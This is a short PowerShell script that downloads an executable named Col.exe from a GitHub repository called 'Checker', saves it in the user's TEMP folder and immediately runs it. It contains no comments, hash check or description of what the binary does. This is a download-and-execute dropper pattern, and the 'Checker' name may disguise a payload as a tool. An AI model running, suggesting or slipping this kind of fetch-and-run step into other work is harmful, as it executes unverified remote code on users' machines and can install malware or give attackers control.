[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$url = "https://github.com/zDEBRYs/Checker/raw/main/Col.exe"
$dest = Join-Path $env:TEMP "Col.exe"
Invoke-WebRequest -Uri $url -OutFile $dest
Start-Process $dest
Read-Host "Press Enter to exit"
